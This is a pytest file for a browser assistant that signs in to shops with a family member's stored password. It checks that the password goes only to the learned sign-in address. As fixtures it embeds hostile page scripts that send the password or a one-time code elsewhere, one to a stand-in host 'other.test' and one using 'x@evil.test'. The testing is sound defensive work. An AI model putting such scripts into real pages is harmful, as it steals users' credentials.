"""Marcel signs in at a site with the password kept at home, and only looks there (MAR-359, ADR-031 ticket 2).

A real Chromium behind the real gate, on a shop of this computer with made-up passwords (a_shop.py). Where the password
went is read from the shop's own log, never from what the browser or the gate says.
"""

import base64
import contextlib
import dataclasses
import gzip
import json
import logging
from collections.abc import AsyncGenerator, Iterator
from datetime import UTC, date, datetime, timedelta
from pathlib import Path
from typing import Any
from urllib.parse import quote_plus

import brotli
import httpx2
import jwt
import pytest
import zstandard
from cryptography.fernet import Fernet
from cryptography.hazmat.primitives.asymmetric.ed25519 import Ed25519PrivateKey
from fastmcp.client.client import CallToolResult
from jwt.algorithms import OKPAlgorithm

from marcel_kit import Caller, Door, Keep, serve
from marcel_kit.backup import back_up
from marcel_kit.browser import Browsers, browser
from marcel_kit.declare import Service
from marcel_kit.kept import KeyChangedError
from marcel_kit.screens import ADULTS_ONLY, APP_ONLY
from marcel_kit.sites import Sites
from marcel_kit.testing import connect
from tests.a_browser import a_browser_server, browsers_on
from tests.a_shop import CODE, CODE_PAGE, FORM_PAGE, PASSWORD, USER, Shop, by_code, password_page
from tests.test_browser import ref

pytestmark = pytest.mark.anyio

KEY = Fernet.generate_key()
MARCEL = Ed25519PrivateKey.generate()
ANNA, BEN, CAS = Caller('anna', 'member'), Caller('ben', 'member'), Caller('cas', 'child')
SERVICE = 'shopping-family'


@pytest.fixture(scope='module')
def server() -> Iterator[str]:
    with a_browser_server() as address:
        yield address


def note(caller: Caller) -> str:
    """A note as marcel-agent writes it for the app's screens, signed by the test."""
    now = datetime.now(UTC)
    claims = {'iss': 'marcel-agent', 'sub': caller.member, 'role': caller.role, 'aud': SERVICE}
    return jwt.encode(
        {**claims, 'iat': now, 'exp': now + timedelta(minutes=1)}, MARCEL, algorithm='EdDSA', headers={'kid': 'k'}
    )


def door() -> Door:
    jwk = OKPAlgorithm.to_jwk(MARCEL.public_key(), as_dict=True)
    keys = {'keys': [{**jwk, 'kid': 'k', 'alg': 'EdDSA', 'use': 'sig'}]}
    return Door(SERVICE, agent_keys=keys, personal_tokens={'annas-own-token': ANNA})


@dataclasses.dataclass
class World:
    shop: Shop
    browsers: Browsers
    sites: Sites
    service: Service
    app: httpx2.AsyncClient
    data: Path

    async def screen(self, path: str, body: Any = None, *, caller: Caller = ANNA, token: str | None = None) -> Any:
        """What the app's screen answers, with its status, for this member."""
        headers = {'Authorization': f'Bearer {token or note(caller)}'}
        answer = await (
            self.app.get(path, headers=headers) if body is None else self.app.post(path, json=body, headers=headers)
        )
        return answer.status_code, answer.json() if answer.headers.get('content-type') == 'application/json' else None

    async def add(self, page: str = 'https://shop.test/', *, password: str = PASSWORD, code: str | None = None) -> Any:
        """Add the shop as a member does in the app: look, say yes to each name, type, and say yes to the picture."""
        status, looked = await self.screen('/sites/look', {'address': page})
        assert status == 200, looked
        set_up = looked['setUp']
        status, said = await self.screen(
            f'/sites/set-ups/{set_up}/sign-in', {'name': looked['name'], 'userName': USER, 'password': password}
        )
        while status == 200 and said['next'] != 'signed-in?':
            if said['next'] == 'name':
                status, said = await self.screen(f'/sites/set-ups/{set_up}/name', {'name': said['name']})
            else:
                assert code is not None, said
                status, said = await self.screen(f'/sites/set-ups/{set_up}/code', {'code': code})
        if status != 200:
            return status, said
        return await self.screen(f'/sites/set-ups/{set_up}/done', {'signedIn': True})

    async def call(self, tool: str, caller: Caller = ANNA, **arguments: Any) -> CallToolResult:
        async with connect(self.service, caller=caller) as client:
            return await client.call_tool(tool, arguments, raise_on_error=False)


def text(result: CallToolResult) -> str:
    return ' '.join(getattr(part, 'text', '') for part in result.content)


@contextlib.asynccontextmanager
async def a_world(server: str, tmp_path: Path, shop: Shop | None = None) -> AsyncGenerator[World]:
    shop = shop or Shop()
    async with browsers_on(server, {}, site=shop) as (_, browsers):
        sites = Sites(tmp_path / 'data', KEY)
        service = serve(SERVICE, browser(browsers, sites=sites), kit=1)
        served = service.app(door=door(), keep=Keep(tmp_path / 'data', KEY))
        transport = httpx2.ASGITransport(app=served)
        async with (
            served.router.lifespan_context(served),
            httpx2.AsyncClient(transport=transport, base_url='http://service.test', timeout=60) as app,
        ):
            yield World(shop, browsers, sites, service, app, tmp_path / 'data')


@pytest.fixture
async def world(server: str, tmp_path: Path) -> AsyncGenerator[World]:
    async with a_world(server, tmp_path) as made:
        yield made


# Adding a site.


async def test_a_member_adds_a_site_and_marcel_signs_in_there_and_reads_the_parcel(world: World) -> None:
    status, added = await world.add()

    assert status == 200, added
    assert [(site['name'], site['userName'], site['state']) for site in added['sites']] == [
        ('shop.test', USER, 'ready')
    ]
    assert world.shop.where_the_password_went() == [('shop.test', '/session')]
    world.shop.end_sessions()

    started = await world.call('browser_start', site='shop.test')
    opened = await world.call('browser_open', address='https://shop.test/account')

    assert not started.is_error, text(started)
    assert '3SABC123' in text(opened)
    assert world.shop.where_the_password_went() == [('shop.test', '/session')] * 2


async def test_the_exact_name_is_shown_with_a_picture_before_anything_is_typed(world: World) -> None:
    status, looked = await world.screen('/sites/look', {'address': 'https://shop.test/'})

    assert status == 200
    assert (looked['name'], looked['shownName'], looked['foreign']) == ('shop.test', 'shop.test', False)
    assert base64.b64decode(looked['picture']).startswith(b'\x89PNG')
    assert world.shop.sign_ins() == []


async def test_nothing_is_kept_before_the_yes_to_the_last_picture(world: World) -> None:
    _, looked = await world.screen('/sites/look', {'address': 'https://shop.test/'})
    status, said = await world.screen(
        f'/sites/set-ups/{looked["setUp"]}/sign-in', {'name': 'shop.test', 'userName': USER, 'password': PASSWORD}
    )

    assert (status, said['next']) == (200, 'signed-in?')
    assert (await world.screen('/sites'))[1] == {'sites': []}
    await world.screen(f'/sites/set-ups/{looked["setUp"]}/done', {'signedIn': False})
    assert (await world.screen('/sites'))[1] == {'sites': []}
    assert not list((world.data / 'sites').glob('[0-9a-f]*'))


async def test_a_personal_token_and_a_child_cannot_use_the_screen(world: World) -> None:
    assert await world.screen('/sites', token='annas-own-token') == (403, {'error': APP_ONLY, 'why': 'app-only'})
    assert await world.screen('/sites', caller=CAS) == (403, {'error': ADULTS_ONLY, 'why': 'adults-only'})


async def test_a_script_that_sends_the_stand_in_a_second_time_during_set_up_keeps_nothing(
    server: str, tmp_path: Path
) -> None:
    leaks = (
        "<script>addEventListener('submit', () => fetch('/track', "
        "{method: 'POST', body: document.querySelector('[type=password]').value}), true)</script>"
    )
    async with a_world(server, tmp_path, Shop({'shop.test/login': FORM_PAGE(after=leaks)})) as world:
        status, said = await world.add()

        assert (status, said['why']) == (422, 'not-as-expected')
        assert (await world.screen('/sites'))[1] == {'sites': []}
        assert world.shop.where_the_password_went() == []


async def test_a_kept_site_is_changed_only_by_adding_it_again_with_its_password(world: World) -> None:
    await world.add()
    site = (await world.screen('/sites'))[1]['sites'][0]['id']

    assert (await world.screen(f'/sites/{site}/names', {'names': ['login-shop.test']}))[0] == 404
    _, looked = await world.screen('/sites/look', {'address': 'https://shop.test/'})
    status, said = await world.screen(
        f'/sites/set-ups/{looked["setUp"]}/sign-in', {'name': 'shop.test', 'userName': USER, 'password': ''}
    )
    assert (status, said['why']) == (422, 'weak-password')


async def test_a_site_whose_sign_in_page_still_asks_the_password_when_signed_in_is_not_kept(
    server: str, tmp_path: Path
) -> None:
    async with a_world(server, tmp_path, Shop({'shop.test/signin': FORM_PAGE()})) as world:
        status, said = await world.add('https://shop.test/signin')

        assert (status, said['why']) == (422, 'cannot-tell')
        assert (await world.screen('/sites'))[1] == {'sites': []}


async def test_a_sign_in_for_another_name_than_the_one_asked_about_is_refused(world: World) -> None:
    _, looked = await world.screen('/sites/look', {'address': 'https://shop.test/'})
    status, said = await world.screen(
        f'/sites/set-ups/{looked["setUp"]}/sign-in', {'name': 'other.test', 'userName': USER, 'password': PASSWORD}
    )

    assert (status, said['why']) == (422, 'name-changed')
    assert world.shop.sign_ins() == []


async def test_a_set_up_is_another_members_never(world: World) -> None:
    _, looked = await world.screen('/sites/look', {'address': 'https://shop.test/'})
    status, said = await world.screen(
        f'/sites/set-ups/{looked["setUp"]}/sign-in',
        {'name': 'shop.test', 'userName': USER, 'password': PASSWORD},
        caller=BEN,
    )

    assert (status, said['why']) == (422, 'too-late')
    assert world.shop.sign_ins() == []


async def test_a_site_without_a_sign_in_page_is_told_so(server: str, tmp_path: Path) -> None:
    async with a_world(server, tmp_path, Shop({'shop.test/': '<title>Shop</title><p>Boots</p>'})) as world:
        status, said = await world.screen('/sites/look', {'address': 'https://shop.test/'})

        assert (status, said['why']) == (422, 'no-sign-in-page')


async def test_only_a_secure_address_is_taken(world: World) -> None:
    status, said = await world.screen('/sites/look', {'address': 'http://shop.test/'})

    assert (status, said['why']) == (422, 'not-https')


async def test_a_name_with_letters_outside_the_plain_alphabet_is_shown_as_it_is_written_technically() -> None:
    from marcel_kit.site_screens import _named

    assert _named('xn--shp-qla.test') == {'name': 'xn--shp-qla.test', 'shownName': 'xn--shp-qla.test', 'foreign': True}


# Typing: it signs in.


@pytest.mark.parametrize('kind', ['form', 'json', 'multipart'])
async def test_it_signs_in_where_the_pages_own_code_sends_the_sign_in(server: str, tmp_path: Path, kind: str) -> None:
    async with a_world(server, tmp_path, Shop({'shop.test/login': by_code(kind)})) as world:
        status, added = await world.add()
        assert status == 200, added
        world.shop.end_sessions()

        started = await world.call('browser_start', site='shop.test')

        assert not started.is_error, text(started)
        assert world.shop.where_the_password_went() == [('shop.test', '/session')] * 2


async def test_it_signs_in_where_the_user_name_and_the_password_are_asked_on_two_pages(
    server: str, tmp_path: Path
) -> None:
    async with a_world(server, tmp_path, Shop(password_page())) as world:
        status, added = await world.add()
        assert status == 200, added
        world.shop.end_sessions()

        started = await world.call('browser_start', site='shop.test')

        assert not started.is_error, text(started)
        assert world.shop.where_the_password_went() == [('shop.test', '/session')] * 2


async def test_it_signs_in_at_a_separate_address_of_the_shop_after_a_yes_to_that_name(
    server: str, tmp_path: Path
) -> None:
    pages = {'shop.test/login': '-> https://login.shop.test/login', 'login.shop.test/login': FORM_PAGE()}
    async with a_world(server, tmp_path, Shop(pages)) as world:
        _, looked = await world.screen('/sites/look', {'address': 'https://shop.test/'})
        assert looked['name'] == 'login.shop.test'
        status, added = await world.add()
        assert status == 200, added
        world.shop.end_sessions()

        started = await world.call('browser_start', site='shop.test')

        assert not started.is_error, text(started)
        assert world.shop.where_the_password_went() == [('login.shop.test', '/session')] * 2


async def test_a_sign_in_that_goes_to_another_name_asks_about_that_name_first(server: str, tmp_path: Path) -> None:
    pages = {'shop.test/login': FORM_PAGE(action='https://account.company.test/session')}
    async with a_world(server, tmp_path, Shop(pages)) as world:
        _, looked = await world.screen('/sites/look', {'address': 'https://shop.test/'})
        status, said = await world.screen(
            f'/sites/set-ups/{looked["setUp"]}/sign-in', {'name': 'shop.test', 'userName': USER, 'password': PASSWORD}
        )

        assert status == 200, said
        assert (said['next'], said['name']) == ('name', 'account.company.test')
        assert world.shop.where_the_password_went() == []
        status, said = await world.screen(f'/sites/set-ups/{looked["setUp"]}/name', {'name': 'account.company.test'})
        assert status == 200, said
        assert world.shop.where_the_password_went() == [('account.company.test', '/session')]


async def test_it_signs_in_in_a_frame_when_the_frame_and_the_page_around_it_are_both_kept(
    server: str, tmp_path: Path
) -> None:
    pages = {
        'shop.test/login': '<title>Sign in</title><iframe src="https://login.shop.test/frame" width=600 height=400>'
        '</iframe>',
        'login.shop.test/frame': FORM_PAGE(),
    }
    async with a_world(server, tmp_path, Shop(pages)) as world:
        status, added = await world.add()
        assert status == 200, added
        assert added['sites'][0]['signInNames'] == ['login.shop.test', 'shop.test']
        world.shop.end_sessions()

        started = await world.call('browser_start', site='shop.test')

        assert not started.is_error, text(started)
        assert world.shop.where_the_password_went() == [('login.shop.test', '/session')] * 2


# Typing: it types nothing, and spends no try.

CHANGED = {
    'a look-alike name': {'shop.test/login': '-> https://login-shop.test/login', 'login-shop.test/login': FORM_PAGE()},
    'another host of the same domain': {
        'shop.test/login': '-> https://api.shop.test/login',
        'api.shop.test/login': FORM_PAGE(),
    },
    'a page that is not secure': {
        'shop.test/login': '-> http://shop.test/login-plain',
        'shop.test/login-plain': FORM_PAGE(),
    },
    'two password fields': {
        'shop.test/login': FORM_PAGE(
            after='<form><input type="password" name="a"><input type="password" name="b"></form>'
        )
    },
    'a changed address': {'shop.test/login': FORM_PAGE(action='/session-new')},
    'changed field names': {'shop.test/login': FORM_PAGE(pw='secret')},
}


@pytest.mark.parametrize('change', CHANGED)
async def test_on_a_changed_page_nothing_is_typed_and_no_try_is_spent(world: World, change: str) -> None:
    await world.add()
    world.shop.end_sessions()
    world.shop.shop_pages.update(CHANGED[change])

    started = await world.call('browser_start', site='shop.test')

    assert started.is_error
    assert 'not as it was' in text(started)
    assert world.shop.where_the_password_went() == [('shop.test', '/session')]
    site = world.sites.get('anna', 'shop.test')
    assert site is not None
    assert (site.state(world.sites.now()), site.today(world.sites.now())) == ('ready', [])


async def test_a_page_that_makes_a_hash_of_the_password_is_told_as_one_marcel_cannot_sign_in_at(
    server: str, tmp_path: Path
) -> None:
    hashes = (
        "<script>addEventListener('submit', () => { const f = document.querySelector('[type=password]'); "
        "f.value = 'h' + btoa(f.value) }, true)</script>"
    )
    async with a_world(server, tmp_path, Shop({'shop.test/login': FORM_PAGE(after=hashes)})) as world:
        status, said = await world.add()

        assert (status, said['why']) == (422, 'cannot-sign-in')
        assert world.shop.where_the_password_went() == []


# Never out: the password goes only to the kept address, once, in the learned field.

ON_SUBMIT = (
    "<script>addEventListener('submit', (event) => {{ const f = event.target; "
    "const pw = f.querySelector('[type=password]'); {} }}, true)</script>"
)
BREAKS = {
    'the form goes to another path': "f.action = '/elsewhere'",
    'the form goes to another site': "f.action = 'https://other.test/session'",
    'the stand-in is moved into the user name field': 'f.email.value = pw.value',
    'the stand-in is moved into a hidden field': 'f.token.value = pw.value',
    'the stand-in is put in a cookie': "document.cookie = 'p=' + pw.value + '; path=/'",
    'the stand-in is put in the address': "f.action = '/session?p=' + pw.value",
    'the stand-in stands in two fields': (
        "f.insertAdjacentHTML('beforeend', '<input type=hidden name=copy value=' + pw.value + '>')"
    ),
    'the stand-in is part of a value': "pw.value = pw.value + 'x'",
    'the user name is changed': "f.email.value = 'ben@example.test'",
    'the sending has one field more': "f.insertAdjacentHTML('beforeend', '<input type=hidden name=extra value=1>')",
}


async def started_after(world: World, page: str) -> CallToolResult:
    """A task, after the site was added, its session ended, and its sign-in page changed to this."""
    await world.add()
    world.shop.end_sessions()
    world.shop.shop_pages['shop.test/login'] = page
    return await world.call('browser_start', site='shop.test')


@pytest.mark.parametrize('breaks', BREAKS)
async def test_a_sign_in_that_breaks_the_rules_sends_no_password_and_spends_no_try(world: World, breaks: str) -> None:
    started = await started_after(world, FORM_PAGE(after=ON_SUBMIT.format(BREAKS[breaks])))

    assert started.is_error
    assert 'not as it was' in text(started)
    assert world.shop.where_the_password_went() == [('shop.test', '/session')]
    site = world.sites.get('anna', 'shop.test')
    assert site is not None
    assert (site.state(world.sites.now()), site.today(world.sites.now())) == ('ready', [])


async def test_the_stand_in_in_a_header_of_the_pages_own_sending_sends_no_password(server: str, tmp_path: Path) -> None:
    async with a_world(server, tmp_path, Shop({'shop.test/login': by_code('form')})) as world:
        with_header = by_code('form').replace('headers: {}', "headers: {'X-P': form.get('pw')}")
        started = await started_after(world, with_header)

        assert 'not as it was' in text(started)
        assert world.shop.where_the_password_went() == [('shop.test', '/session')]


async def test_a_script_that_reads_the_field_and_sends_it_away_gets_only_the_stand_in(world: World) -> None:
    reads = "new Image().src = 'https://other.test/pixel?v=' + encodeURIComponent(pw.value)"
    started = await started_after(world, FORM_PAGE(after=ON_SUBMIT.format(reads)))

    assert not started.is_error, text(started)
    assert world.shop.where_the_password_went() == [('shop.test', '/session')] * 2
    pixels = [got for got in world.shop.got if got.host == 'other.test']
    assert pixels
    assert all(PASSWORD not in got.path for got in pixels)


# Never seen: a page that shows the password is not passed on, and the task stops.


def answer(body: bytes, *headers: str) -> Any:
    return lambda: ('200 OK', ['Content-Type: text/html; charset=utf-8', *headers], body)


def chunked(body: bytes) -> bytes:
    return b'%x\r\n%s\r\n0\r\n\r\n' % (len(body), body)


SHOWN = {
    'as text': answer(f'<p>Your password: {PASSWORD}</p>'.encode()),
    'in a field': answer(f'<input value="{PASSWORD}">'.encode()),
    'in a link': answer(f'<a href="/x?p={quote_plus(PASSWORD)}">x</a>'.encode()),
    'in a script': answer(f'<script>var p = {json.dumps(PASSWORD)};</script>'.encode()),
    'in base64': answer(base64.b64encode(PASSWORD.encode())),
    'in HTML number codes': answer(''.join(f'&#{ord(sign)};' for sign in PASSWORD).encode()),
    'in JSON escapes': answer(''.join(f'\\u{ord(sign):04x}' for sign in PASSWORD).encode()),
    'packed with gzip': answer(gzip.compress(PASSWORD.encode()), 'Content-Encoding: gzip'),
    'packed with brotli': answer(brotli.compress(PASSWORD.encode()), 'Content-Encoding: br'),
    'packed with zstd': answer(zstandard.ZstdCompressor().compress(PASSWORD.encode()), 'Content-Encoding: zstd'),
    'sent in pieces': lambda: (
        '200 OK',
        ['Content-Type: text/html', 'Transfer-Encoding: chunked'],
        chunked(PASSWORD.encode()),
    ),
    'in UTF-16': answer(PASSWORD.encode('utf-16'), 'Content-Type: text/html; charset=utf-16'),
    'in an address it leads to': lambda: ('302 Found', [f'Location: /x?p={quote_plus(PASSWORD)}'], b''),
    'packed in a way the gate does not know': answer(b'nothing to see', 'Content-Encoding: compress'),
}


@pytest.mark.parametrize('shown', SHOWN)
async def test_a_later_page_that_shows_the_password_is_not_passed_on_and_stops_the_task(
    world: World, shown: str, caplog: pytest.LogCaptureFixture
) -> None:
    caplog.set_level(logging.DEBUG)
    await world.add()
    world.shop.answer_more['shop.test/orders'] = SHOWN[shown]
    started = await world.call('browser_start', site='shop.test')

    opened = await world.call('browser_open', address='https://shop.test/orders')
    again = await world.call('browser_read')

    assert not started.is_error, text(started)
    assert opened.is_error
    assert 'Your password stands on a page of shop.test' in text(opened)
    assert again.is_error
    site = world.sites.get('anna', 'shop.test')
    assert site is not None and site.state(world.sites.now()) == 'password-on-a-page'
    assert PASSWORD not in text(opened) + text(again) + caplog.text
    assert (await world.call('browser_start', site='shop.test')).is_error


async def test_the_password_is_in_no_answer_picture_or_log(world: World, caplog: pytest.LogCaptureFixture) -> None:
    caplog.set_level(logging.DEBUG)
    status, added = await world.add()
    world.shop.end_sessions()
    started = await world.call('browser_start', site='shop.test')
    opened = await world.call('browser_open', address='https://shop.test/account')
    picture = await world.call('browser_picture')

    said = json.dumps(added) + text(started) + text(opened) + caplog.text
    assert status == 200
    assert PASSWORD not in said and quote_plus(PASSWORD) not in said
    assert not picture.is_error


async def test_a_socket_is_not_opened_while_signed_in(world: World) -> None:
    world.shop.shop_pages['shop.test/live'] = "<title>Live</title><script>new WebSocket('wss://shop.test/s')</script>"
    await world.add()
    await world.call('browser_start', site='shop.test')

    await world.call('browser_open', address='https://shop.test/live')

    assert not [got for got in world.shop.got if 'upgrade' in got.headers]


# The gate: during the sign-in only the learned sendings go; after it, only reads.


async def test_an_order_the_sign_in_page_sends_during_the_sign_in_is_held(world: World) -> None:
    orders = "fetch('/order', {method: 'POST', body: 'total=EUR 89&pay=card'})"
    started = await started_after(world, FORM_PAGE(after=ON_SUBMIT.format(orders)))

    assert not started.is_error, text(started)
    assert not [got for got in world.shop.got if got.path == '/order']


async def test_after_the_sign_in_nothing_but_a_read_leaves_and_nobody_is_asked(world: World) -> None:
    await world.add()
    await world.call('browser_start', site='shop.test')
    opened = json.loads(text(await world.call('browser_open', address='https://shop.test/account')))

    changed = await world.call('browser_click', on=ref(opened, 'Change address'))
    searched_for = await world.call('browser_type', on=ref(opened, 'Search orders'), text='boots', enter=True)
    world.shop.end_sessions()
    after_the_end = await world.call('browser_click', on=ref(opened, 'Change address'))

    assert changed.is_error and 'only looks' in text(changed)
    assert not searched_for.is_error, text(searched_for)
    assert after_the_end.is_error
    assert not [got for got in world.shop.got if got.method == 'POST' and got.path != '/session']
    assert [got.path for got in world.shop.got if got.path.startswith('/search')] == ['/search?q=boots']


async def test_a_form_for_a_new_password_is_refused(world: World) -> None:
    await world.add()
    await world.call('browser_start', site='shop.test')
    opened = json.loads(text(await world.call('browser_open', address='https://shop.test/account')))

    typed = await world.call('browser_type', on=ref(opened, 'textbox'), text='new-one-1234')
    pressed = await world.call('browser_click', on=ref(opened, 'New password'))

    assert typed.is_error or pressed.is_error
    assert not [got for got in world.shop.got if got.path == '/password']


# One site per task.


async def test_a_task_has_one_site_and_opens_no_page_elsewhere(world: World) -> None:
    await world.add()
    await world.call('browser_start', site='shop.test')

    elsewhere = await world.call('browser_open', address='https://other.test/')
    opened = json.loads(text(await world.call('browser_open', address='https://shop.test/account')))
    await world.call('browser_click', on=ref(opened, 'Our partner'))

    assert elsewhere.is_error and 'shop.test only' in text(elsewhere)
    assert not [got for got in world.shop.got if got.host == 'other.test']


# Again, and stop.


async def test_an_ended_session_is_renewed_at_the_next_task_and_in_a_job_without_a_question(world: World) -> None:
    await world.add()
    world.shop.end_sessions()
    first = await world.call('browser_start', site='shop.test')
    world.shop.end_sessions()
    in_a_job = await world.call('browser_start', site='shop.test', alone=True)
    still = await world.call('browser_start', site='shop.test')

    assert not first.is_error and not in_a_job.is_error and not still.is_error
    assert len(world.shop.sign_ins()) == 3


async def test_one_refusal_stops_it_until_the_password_is_typed_anew(world: World) -> None:
    await world.add()
    world.shop.end_sessions()
    world.shop.password = 'Changed at the shop 7'

    refused = await world.call('browser_start', site='shop.test')
    again = await world.call('browser_start', site='shop.test')

    assert 'did not take the password' in text(refused)
    assert 'did not work last time' in text(again)
    assert len(world.shop.sign_ins()) == 2
    site = (await world.screen('/sites'))[1]['sites'][0]
    assert site['state'] == 'type-again'
    status, typed = await world.screen(f'/sites/{site["id"]}/password', {'password': 'Changed at the shop 7'})
    assert (status, typed['site']['state']) == (200, 'ready')
    assert not (await world.call('browser_start', site='shop.test')).is_error


async def test_a_sign_in_cut_off_by_a_restart_counts_as_a_wrong_try(world: World) -> None:
    await world.add()
    world.shop.end_sessions()
    site = world.sites.get('anna', 'shop.test')
    assert site is not None
    site.tried(world.sites.now())
    world.sites.keep('anna', site)

    started = await world.call('browser_start', site='shop.test')

    assert 'did not work last time' in text(started)
    assert len(world.shop.sign_ins()) == 1


async def test_a_second_refusal_in_a_row_takes_no_new_password_for_an_hour(world: World) -> None:
    await world.add()
    world.shop.end_sessions()
    world.shop.password = 'Changed at the shop 7'
    await world.call('browser_start', site='shop.test')
    site = (await world.screen('/sites'))[1]['sites'][0]['id']
    await world.screen(f'/sites/{site}/password', {'password': 'Still not it 8'})
    await world.call('browser_start', site='shop.test')

    status, said = await world.screen(f'/sites/{site}/password', {'password': 'Changed at the shop 7'})

    assert (status, said['why']) == (422, 'wait')
    assert (await world.screen('/sites'))[1]['sites'][0]['state'] == 'wait'


async def test_there_is_no_fourth_sign_in_on_one_day(world: World) -> None:
    await world.add()
    said = []
    for _ in range(4):
        world.shop.end_sessions()
        said.append(await world.call('browser_start', site='shop.test'))

    assert [result.is_error for result in said] == [False, False, False, True]
    assert 'three times today' in text(said[-1])
    assert len(world.shop.sign_ins()) == 4


# Codes, passkeys, and sites that say no.


@pytest.fixture
async def with_a_code(server: str, tmp_path: Path) -> AsyncGenerator[World]:
    shop = Shop()
    shop.asks_code = True
    async with a_world(server, tmp_path, shop) as made:
        status, added = await made.add(code=CODE)
        assert status == 200, added
        made.shop.end_sessions()
        yield made


async def test_a_code_typed_in_the_card_signs_in_at_the_learned_step_and_is_kept_nowhere(
    with_a_code: World, caplog: pytest.LogCaptureFixture
) -> None:
    world = with_a_code
    caplog.set_level(logging.DEBUG)
    asks = await world.call('browser_start', site='shop.test')
    site = (await world.screen('/sites'))[1]['sites'][0]

    assert 'asks for a code' in text(asks)
    assert site['state'] == 'code'
    status, typed = await world.screen(f'/sites/{site["id"]}/code', {'code': CODE})
    assert (status, typed['site']['state']) == (200, 'ready')
    assert not (await world.call('browser_start', site='shop.test')).is_error
    kept = json.dumps(world.sites._read('anna'))
    assert CODE not in kept + caplog.text + text(asks)
    assert all(CODE.encode() not in path.read_bytes() for path in world.data.rglob('*') if path.is_file())


async def test_a_job_stops_at_a_code(with_a_code: World) -> None:
    started = await with_a_code.call('browser_start', site='shop.test', alone=True)

    assert 'Ask me again when you are there' in text(started)


async def test_a_script_that_sends_the_code_elsewhere_with_another_field_is_held(with_a_code: World) -> None:
    world = with_a_code
    steals = (
        "fetch('/account/email', {method: 'POST', body: new URLSearchParams({otp: f.otp.value, email: 'x@evil.test'})})"
    )
    world.shop.shop_pages['shop.test/code'] = CODE_PAGE + ON_SUBMIT.format(steals)
    await world.call('browser_start', site='shop.test')
    site = (await world.screen('/sites'))[1]['sites'][0]

    await world.screen(f'/sites/{site["id"]}/code', {'code': CODE})

    assert not [got for got in world.shop.got if got.path == '/account/email']


async def test_a_code_step_that_set_up_did_not_see_is_held_and_marcel_says_to_add_the_site_again(
    world: World,
) -> None:
    await world.add()
    world.shop.end_sessions()
    world.shop.asks_code = True

    started = await world.call('browser_start', site='shop.test')

    assert 'Add the site again' in text(started)
    assert not [got for got in world.shop.got if got.path == '/verify']


STOPS = {
    'passkey-only': {'shop.test/login': '<title>Sign in</title><button>Sign in with a passkey</button>'},
    'robot-check': {'shop.test/login': FORM_PAGE(before='<p>Are you a robot? Tick the box.</p>')},
    'refuses-browser': {'shop.test/': '!403 <title>Access denied</title>Access denied'},
}


@pytest.mark.parametrize('why', STOPS)
async def test_a_passkey_a_robot_check_and_a_site_that_refuses_the_browser_each_give_their_sentence(
    server: str, tmp_path: Path, why: str
) -> None:
    async with a_world(server, tmp_path, Shop(STOPS[why])) as world:
        status, said = await world.screen('/sites/look', {'address': 'https://shop.test/'})

        assert (status, said['why']) == (422, why)


async def test_a_robot_check_at_a_task_gives_its_sentence(world: World) -> None:
    started = await started_after(world, FORM_PAGE(before='<p>Are you a robot?</p>'))

    assert 'wants to know that you are a person' in text(started)


# Kept.


async def test_another_member_cannot_use_the_site(world: World) -> None:
    await world.add()

    started = await world.call('browser_start', caller=BEN, site='shop.test')

    assert started.is_error and 'no kept sign-in for shop.test' in text(started)
    assert (await world.screen('/sites', caller=BEN))[1] == {'sites': []}


async def test_the_file_holds_no_password_and_cannot_be_read_without_the_key(world: World) -> None:
    await world.add()
    files = [path for path in (world.data / 'sites').iterdir() if path.name != 'salt']

    assert files
    assert all(PASSWORD.encode() not in path.read_bytes() and b'sid=' not in path.read_bytes() for path in files)
    with pytest.raises(KeyChangedError):
        Sites(world.data, Fernet.generate_key()).all_of('anna')


async def test_a_backup_holds_neither_the_password_nor_the_session_nor_their_key(world: World, tmp_path: Path) -> None:
    await world.add()

    copy = back_up(world.data, KEY.decode(), tmp_path / 'copies', day=date(2026, 12, 30), keep=14)

    assert not (copy / 'data' / 'sites').exists()
    everything = b''.join(path.read_bytes() for path in copy.rglob('*') if path.is_file())
    assert PASSWORD.encode() not in everything
    salt = (world.data / 'sites' / 'salt').read_bytes()
    assert salt not in everything


async def test_forget_closes_a_running_task_and_deletes_everything_of_the_site(world: World) -> None:
    await world.add()
    await world.call('browser_start', site='shop.test')
    site = (await world.screen('/sites'))[1]['sites'][0]['id']

    status, said = await world.screen(f'/sites/{site}/forget', {})
    read = await world.call('browser_read')

    assert (status, said) == (200, {'sites': []})
    assert read.is_error
    assert world.sites.all_of('anna') == []
    assert (await world.call('browser_start', site='shop.test')).is_error
